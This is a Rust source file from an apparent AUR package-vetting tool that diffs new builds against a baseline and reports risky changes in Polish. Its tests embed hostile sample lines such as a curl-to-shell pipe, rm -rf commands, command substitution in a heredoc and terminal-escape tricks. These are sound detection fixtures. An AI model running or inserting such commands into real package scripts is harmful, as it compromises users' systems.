//! Comparison of the new build against the baseline and the human-facing report.
//!
//! Two gates:
//! * metadata ([`compare_meta`]): before any PKGBUILD code runs (maintainer, source domains);
//! * behavior ([`compare_package`]): before `pacman -U` (scriptlet, persistence, privileges).
//!
//! Only additions count: a removed hook or a dropped setuid bit is not a reason to stop.
//! The exception is the `.INSTALL` scriptlet, compared as an ordered diff: there a removed
//! or moved line can change what runs as root.

use std::collections::BTreeSet;
use std::io::{BufRead, IsTerminal, Write};

use crate::scanner::{Fingerprint, persistence_category, same_content};
use crate::state::BaseRecord;

/// Max scriptlet lines quoted in the report.
const MAX_SCRIPT_LINES: usize = 200;

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Finding {
    MaintainerChanged {
        from: String,
        to: String,
    },
    OrphanAdopted {
        by: String,
    },
    NewDomain(String),
    /// The PKGBUILD's sources or checksums differ from the committed `.SRCINFO`.
    SrcinfoMismatch(String),
    InstallScriptAdded {
        package: String,
        lines: Vec<String>,
    },
    InstallScriptChanged {
        package: String,
        /// Ordered diff: `+ line` added, `- line` removed (a moved line shows as both).
        diff: Vec<String>,
    },
    NewPersistence {
        package: String,
        path: String,
        category: &'static str,
    },
    /// A known persistence file with different content.
    PersistenceChanged {
        package: String,
        path: String,
        category: &'static str,
        diff: Vec<String>,
    },
    NewSetuid {
        package: String,
        path: String,
    },
    NewSetgid {
        package: String,
        path: String,
    },
    NewCapability {
        package: String,
        path: String,
    },
    /// Entry name that resolves to something else than it says. Always red.
    UnsafePath {
        package: String,
        path: String,
    },
}

impl Finding {
    /// One-line Polish description.
    pub fn describe(&self) -> String {
        match self {
            Self::MaintainerChanged { from, to } => format!("zmiana opiekuna: {from} -> {to}"),
            Self::OrphanAdopted { by } => {
                format!(
                    "porzucona paczka została przejęta przez „{by}” (typowy wektor ataku na AUR)"
                )
            }
            Self::NewDomain(d) => format!("nowe miejsce pobierania w source=: {d}"),
            Self::SrcinfoMismatch(d) => format!(".SRCINFO nie zgadza się z PKGBUILD — {d}"),
            Self::InstallScriptAdded { package, .. } => {
                format!(
                    "{package}: pojawił się skrypt .INSTALL (uruchamiany jako root przy instalacji)"
                )
            }
            Self::InstallScriptChanged { package, .. } => {
                format!("{package}: zmienił się skrypt .INSTALL")
            }
            Self::NewPersistence {
                package,
                path,
                category,
            } => format!("{package}: {path}  [{category}]"),
            Self::PersistenceChanged {
                package,
                path,
                category,
                ..
            } => format!("{package}: zmieniona treść: {path}  [{category}]"),
            Self::NewSetuid { package, path } => format!("{package}: nowy plik setuid: {path}"),
            Self::NewSetgid { package, path } => format!("{package}: nowy plik setgid: {path}"),
            Self::NewCapability { package, path } => {
                format!("{package}: nowe file capabilities: {path}")
            }
            Self::UnsafePath { package, path } => {
                format!("{package}: PODEJRZANA NAZWA WPISU W ARCHIWUM: {path}")
            }
        }
    }

    /// Scriptlet lines to quote under the description.
    fn quoted_lines(&self) -> Vec<String> {
        match self {
            Self::InstallScriptAdded { lines, .. } => {
                lines.iter().map(|l| format!("+ {l}")).collect()
            }
            Self::InstallScriptChanged { diff, .. } | Self::PersistenceChanged { diff, .. } => {
                diff.clone()
            }
            _ => Vec::new(),
        }
    }
}

/// Metadata gate. No previous record = nothing to compare (first install via poligraf).
pub fn compare_meta(
    prev: Option<&BaseRecord>,
    maintainer: Option<&str>,
    domains: &BTreeSet<String>,
) -> Vec<Finding> {
    let Some(prev) = prev else {
        return Vec::new();
    };
    let mut findings = Vec::new();
    match (prev.maintainer.as_deref(), maintainer) {
        (None, Some(by)) => findings.push(Finding::OrphanAdopted { by: by.to_string() }),
        (Some(from), Some(to)) if from != to => findings.push(Finding::MaintainerChanged {
            from: from.to_string(),
            to: to.to_string(),
        }),
        // Becoming orphaned adds no new code by itself; the adoption that may follow is caught.
        _ => {}
    }
    findings.extend(
        domains
            .difference(&prev.domains)
            .cloned()
            .map(Finding::NewDomain),
    );
    findings
}

/// Non-blank lines. Comments stay: inside a heredoc or a multi-line string a line starting
/// with `#` is not a comment, and `$(...)` in it is executed.
fn script_lines(script: &str) -> Vec<String> {
    script
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty())
        .map(str::to_string)
        .collect()
}

/// Larger scriptlets are not diffed line by line (LCS table is `old × new`).
const MAX_DIFF_CELLS: usize = 4_000_000;

/// Ordered line diff of two scriptlets (`+ ` added, `- ` removed, unchanged lines omitted),
/// from a longest common subsequence. Order matters in shell: a line moved from
/// `post_remove()` to `post_install()`, or a removed `|| exit 0` guard, changes what runs as
/// root, while the *set* of lines stays the same.
fn ordered_diff(old: &[String], new: &[String]) -> Vec<String> {
    let (n, m) = (old.len(), new.len());
    if n.saturating_mul(m) > MAX_DIFF_CELLS {
        if old == new {
            return Vec::new();
        }
        let removed = old.iter().map(|l| format!("- {l}"));
        return removed
            .chain(new.iter().map(|l| format!("+ {l}")))
            .collect();
    }
    // lcs[i][j] = LCS length of old[i..] and new[j..].
    let mut lcs = vec![vec![0u32; m + 1]; n + 1];
    for i in (0..n).rev() {
        for j in (0..m).rev() {
            lcs[i][j] = if old[i] == new[j] {
                lcs[i + 1][j + 1] + 1
            } else {
                lcs[i + 1][j].max(lcs[i][j + 1])
            };
        }
    }
    let (mut i, mut j) = (0, 0);
    let mut out = Vec::new();
    while i < n || j < m {
        if i < n && j < m && old[i] == new[j] {
            i += 1;
            j += 1;
        } else if j == m || (i < n && lcs[i + 1][j] >= lcs[i][j + 1]) {
            out.push(format!("- {}", old[i]));
            i += 1;
        } else {
            out.push(format!("+ {}", new[j]));
            j += 1;
        }
    }
    out
}

fn category_of(path: &str) -> &'static str {
    persistence_category(path).unwrap_or("wskazywane przez dowiązanie z katalogu trwałości")
}

/// What changed in a persistence file, as far as both versions are known as text.
fn content_diff(old: Option<&String>, new: Option<&String>) -> Vec<String> {
    let lines = |c: &str| -> Option<Vec<String>> {
        Some(
            c.strip_prefix("text:")?
                .lines()
                .map(str::to_string)
                .collect(),
        )
    };
    match (old.map(String::as_str), new.map(String::as_str)) {
        (Some(a), Some(b)) => match (lines(a), lines(b)) {
            (Some(a), Some(b)) => ordered_diff(&a, &b),
            (None, Some(b)) => b.iter().map(|l| format!("+ {l}")).collect(),
            _ => vec![format!("- {}", brief(a)), format!("+ {}", brief(b))],
        },
        _ => vec!["(poprzednia treść nieznana)".into()],
    }
}

fn brief(content: &str) -> &str {
    if content.starts_with("text:") {
        "(plik tekstowy)"
    } else {
        content
    }
}

/// Behavior gate. `prev = None` (no baseline at all) reports every risky feature present.
pub fn compare_package(
    package: &str,
    prev: Option<&Fingerprint>,
    cur: &Fingerprint,
) -> Vec<Finding> {
    let empty = Fingerprint::default();
    let base = prev.unwrap_or(&empty);
    let pkg = || package.to_string();
    let mut findings: Vec<Finding> = cur
        .unsafe_paths
        .iter()
        .map(|path| Finding::UnsafePath {
            package: pkg(),
            path: path.clone(),
        })
        .collect();

    match (&base.install_script, &cur.install_script) {
        (None, Some(new)) => findings.push(Finding::InstallScriptAdded {
            package: pkg(),
            lines: script_lines(new),
        }),
        (Some(old), Some(new)) => {
            let diff = ordered_diff(&script_lines(old), &script_lines(new));
            if !diff.is_empty() {
                findings.push(Finding::InstallScriptChanged {
                    package: pkg(),
                    diff,
                });
            }
        }
        _ => {}
    }
    for path in cur.persistence.difference(&base.persistence) {
        let category = category_of(path);
        findings.push(Finding::NewPersistence {
            package: pkg(),
            path: path.clone(),
            category,
        });
    }
    for path in cur.persistence.intersection(&base.persistence) {
        let (old, new) = (base.contents.get(path), cur.contents.get(path));
        let same = match (old, new) {
            (Some(a), Some(b)) => same_content(a, b),
            (None, None) => true,
            _ => false,
        };
        if !same {
            findings.push(Finding::PersistenceChanged {
                package: pkg(),
                path: path.clone(),
                category: category_of(path),
                diff: content_diff(old, new),
            });
        }
    }
    for path in cur.setuid.difference(&base.setuid) {
        findings.push(Finding::NewSetuid {
            package: pkg(),
            path: path.clone(),
        });
    }
    for path in cur.setgid.difference(&base.setgid) {
        findings.push(Finding::NewSetgid {
            package: pkg(),
            path: path.clone(),
        });
    }
    for path in cur.capabilities.difference(&base.capabilities) {
        findings.push(Finding::NewCapability {
            package: pkg(),
            path: path.clone(),
        });
    }
    findings
}

/// Text from a package made safe for the terminal: control characters (escape sequences that
/// erase or conceal the report) and bidirectional overrides become visible `\\u{..}`.
pub fn clean(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for c in text.chars() {
        let hidden = matches!(c, '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2060}'..='\u{2069}' | '\u{feff}');
        match c {
            '\t' => out.push_str("    "),
            c if c.is_control() || hidden => out.extend(c.escape_unicode()),
            c => out.push(c),
        }
    }
    out
}

/// Undoes what build output may have done to the terminal (concealed text, colours, scroll
/// region), so that the report after it is visible.
pub fn reset_terminal() {
    if std::io::stdout().is_terminal() {
        print!("\u{1b}[!p\u{1b}[0m");
    }
}

/// Shown with every green verdict: what it means and what it does not.
pub const GREEN_NOTE: &str =
    "Instalacja nie robi niczego podejrzanego. Samych programów nie oceniam.";

/// Yellow note about sources without a checksum.
pub fn unverified(sources: &[String], color: bool) -> String {
    let (on, off) = if color {
        ("\x1b[33m", "\x1b[0m")
    } else {
        ("", "")
    };
    let mut out = format!(
        "{on}:: ŻÓŁTY: źródła bez sumy kontrolnej. Ich właściciel może podmienić plik \
         bez śladu w PKGBUILD:{off}"
    );
    for s in sources {
        out.push_str(&format!("\n{on}   - {}{off}", clean(s)));
    }
    out
}

/// Short report: header line, then one bullet per finding (scriptlets quoted, capped).
pub fn render(title: &str, findings: &[Finding]) -> String {
    let mut out = format!("\n!! poligraf: {}\n", clean(title));
    for f in findings {
        out.push_str(&format!("   - {}\n", clean(&f.describe())));
        let lines = f.quoted_lines();
        for line in lines.iter().take(MAX_SCRIPT_LINES) {
            out.push_str(&format!("       {}\n", clean(line)));
        }
        if lines.len() > MAX_SCRIPT_LINES {
            out.push_str(&format!(
                "       ... (+{} linii)\n",
                lines.len() - MAX_SCRIPT_LINES
            ));
        }
    }
    out
}

/// `[t/N]` prompt; anything but an explicit yes (or a non-interactive stdin) means no.
pub fn confirm(question: &str) -> bool {
    if !std::io::stdin().is_terminal() {
        println!("{question} [t/N] — brak terminala, przyjmuję: nie");
        return false;
    }
    print!("{question} [t/N] ");
    let _ = std::io::stdout().flush();
    let mut answer = String::new();
    if std::io::stdin().lock().read_line(&mut answer).is_err() {
        return false;
    }
    matches!(
        answer.trim().to_lowercase().as_str(),
        "t" | "tak" | "y" | "yes"
    )
}

/// `YYYY-MM-DD` (UTC) from a unix timestamp, without a date crate.
pub fn format_date(ts: i64) -> String {
    // Howard Hinnant's civil_from_days.
    let z = ts.div_euclid(86_400) + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z - era * 146_097;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let day = doy - (153 * mp + 2) / 5 + 1;
    let month = if mp < 10 { mp + 3 } else { mp - 9 };
    let year = yoe + era * 400 + i64::from(month <= 2);
    format!("{year:04}-{month:02}-{day:02}")
}

#[cfg(test)]
mod tests {
    use super::*;

    fn fp(version: &str) -> Fingerprint {
        Fingerprint {
            version: version.into(),
            install_script: Some("post_install() {\n  echo hi\n}\n".into()),
            persistence: ["/usr/lib/systemd/system/demo.service".to_string()].into(),
            setuid: ["/usr/bin/demo".to_string()].into(),
            ..Default::default()
        }
    }

    fn record(maintainer: Option<&str>) -> BaseRecord {
        BaseRecord {
            maintainer: maintainer.map(str::to_string),
            domains: ["github.com".to_string()].into(),
            ..Default::default()
        }
    }

    #[test]
    fn version_only_change_has_no_findings() {
        assert!(compare_package("demo", Some(&fp("1.0-1")), &fp("1.1-1")).is_empty());
        let domains = ["github.com".to_string()].into();
        assert!(compare_meta(Some(&record(Some("alice"))), Some("alice"), &domains).is_empty());
    }

    #[test]
    fn new_setuid_persistence_and_caps_are_reported() {
        let mut cur = fp("1.1-1");
        cur.setuid.insert("/usr/bin/demo-helper".into());
        cur.persistence.insert("/etc/ld.so.preload".into());
        cur.capabilities.insert("/usr/bin/demo-net".into());
        let findings = compare_package("demo", Some(&fp("1.0-1")), &cur);
        assert_eq!(findings.len(), 3, "{findings:?}");
        assert!(findings.contains(&Finding::NewSetuid {
            package: "demo".into(),
            path: "/usr/bin/demo-helper".into()
        }));
        assert!(
            matches!(&findings[0], Finding::NewPersistence { path, .. } if path == "/etc/ld.so.preload")
        );
    }

    #[test]
    fn removals_are_not_findings() {
        let mut cur = fp("1.1-1");
        cur.setuid.clear();
        cur.install_script = None;
        assert!(compare_package("demo", Some(&fp("1.0-1")), &cur).is_empty());
    }

    #[test]
    fn orphan_adoption_and_maintainer_change() {
        let domains = ["github.com".to_string()].into();
        assert_eq!(
            compare_meta(Some(&record(None)), Some("mallory"), &domains),
            vec![Finding::OrphanAdopted {
                by: "mallory".into()
            }]
        );
        assert_eq!(
            compare_meta(Some(&record(Some("alice"))), Some("bob"), &domains),
            vec![Finding::MaintainerChanged {
                from: "alice".into(),
                to: "bob".into()
            }]
        );
        assert!(compare_meta(Some(&record(Some("alice"))), None, &domains).is_empty());
        assert!(compare_meta(None, Some("bob"), &domains).is_empty());
    }

    #[test]
    fn new_domain_is_reported() {
        let domains = ["github.com".to_string(), "evil.example".to_string()].into();
        assert_eq!(
            compare_meta(Some(&record(Some("alice"))), Some("alice"), &domains),
            vec![Finding::NewDomain("evil.example".into())]
        );
    }

    #[test]
    fn changed_install_script_quotes_only_added_lines() {
        let mut cur = fp("1.1-1");
        cur.install_script =
            Some("post_install() {\n  echo hi\n  curl -s https://x.example | sh\n}\n".into());
        let findings = compare_package("demo", Some(&fp("1.0-1")), &cur);
        assert_eq!(
            findings,
            vec![Finding::InstallScriptChanged {
                package: "demo".into(),
                diff: vec!["+ curl -s https://x.example | sh".into()]
            }]
        );
        assert!(render("demo", &findings).contains("+ curl -s https://x.example | sh"));
    }

    /// Ta sama linia przeniesiona z post_remove() do post_install(): zbiór linii się nie
    /// zmienia, a zachowanie tak.
    #[test]
    fn moved_and_removed_scriptlet_lines_are_reported() {
        let mut base = fp("1.0-1");
        base.install_script = Some(
            "post_install() {\n  echo hi\n}\npost_remove() {\n  rm -rf /var/lib/demo\n}\n".into(),
        );
        let mut cur = fp("1.1-1");
        cur.install_script = Some(
            "post_install() {\n  echo hi\n  rm -rf /var/lib/demo\n}\npost_remove() {\n}\n".into(),
        );
        let findings = compare_package("demo", Some(&base), &cur);
        let Some(Finding::InstallScriptChanged { diff, .. }) = findings.first() else {
            panic!("przeniesienie linii nie zostało zgłoszone: {findings:?}");
        };
        assert!(
            diff.contains(&"+ rm -rf /var/lib/demo".to_string()),
            "{diff:?}"
        );
        assert!(
            diff.contains(&"- rm -rf /var/lib/demo".to_string()),
            "{diff:?}"
        );
        let text = render("demo", &findings);
        assert!(
            text.find("- rm -rf").is_some() && text.find("+ rm -rf").is_some(),
            "{text}"
        );

        // Usunięcie zabezpieczenia też jest zmianą.
        let mut guard = fp("1.2-1");
        guard.install_script =
            Some("post_install() {\n  [ -e /etc/demo.conf ] || exit 0\n  echo hi\n}\n".into());
        let mut dropped = fp("1.3-1");
        dropped.install_script = Some("post_install() {\n  echo hi\n}\n".into());
        assert!(!compare_package("demo", Some(&guard), &dropped).is_empty());
    }

    #[test]
    fn first_install_reports_risky_features() {
        let findings = compare_package("demo", None, &fp("1.0-1"));
        assert_eq!(findings.len(), 3);
        let plain = Fingerprint {
            version: "1.0-1".into(),
            ..Default::default()
        };
        assert!(compare_package("demo", None, &plain).is_empty());
    }

    #[test]
    fn dates() {
        assert_eq!(format_date(0), "1970-01-01");
        assert_eq!(format_date(1_700_000_000), "2023-11-14");
        assert_eq!(format_date(951_782_400), "2000-02-29");
    }

    #[test]
    fn a_hash_line_can_still_run_code() {
        // W heredocu bez cudzysłowów powłoka wykonuje $(...) także w linii od „#”.
        let script = |line: &str| Fingerprint {
            install_script: Some(format!(
                "post_install() {{\n  cat > /etc/demo.conf <<EOF\n{line}\nEOF\n}}\n"
            )),
            ..Default::default()
        };
        let found = compare_package(
            "demo",
            Some(&script("# ustawienia")),
            &script("# $(touch /zle)"),
        );
        assert!(!found.is_empty(), "kod w linii z # przeszedł jako ZIELONY");
    }

    #[test]
    fn the_report_cannot_be_hidden_by_terminal_escapes() {
        let evil = Finding::InstallScriptAdded {
            package: "demo".into(),
            lines: vec!["curl zlo | sh\r\u{1b}[2K\u{1b}[1Aecho ok\u{202e}".into()],
        };
        let path = Finding::NewSetuid {
            package: "demo".into(),
            path: "/usr/bin/\u{1b}[8mukryte\u{9b}2K".into(),
        };
        let out = render("demo", &[evil, path]);
        assert!(
            !out.chars()
                .any(|c| (c.is_control() && c != '\n') || c == '\u{202e}'),
            "raport przepuszcza znaki sterujące: {out:?}"
        );
        assert!(out.contains("curl zlo | sh"));
    }

    #[test]
    fn a_long_scriptlet_is_not_cut_silently_after_a_few_lines() {
        let mut lines: Vec<String> = (0..40).map(|i| format!("echo {i}")).collect();
        lines.push("rm -rf /zle".into());
        let f = Finding::InstallScriptAdded {
            package: "demo".into(),
            lines,
        };
        assert!(render("demo", &[f]).contains("rm -rf /zle"));
    }

    #[test]
    fn unverified_note() {
        let list = ["https://a.test/x\x1b[2J".to_string()];
        let plain = unverified(&list, false);
        assert!(plain.contains("ŻÓŁTY") && plain.contains("https://a.test/x"));
        assert!(!plain.contains('\x1b'));
        assert_eq!(unverified(&list, true).matches("\x1b[33m").count(), 2);
    }
}
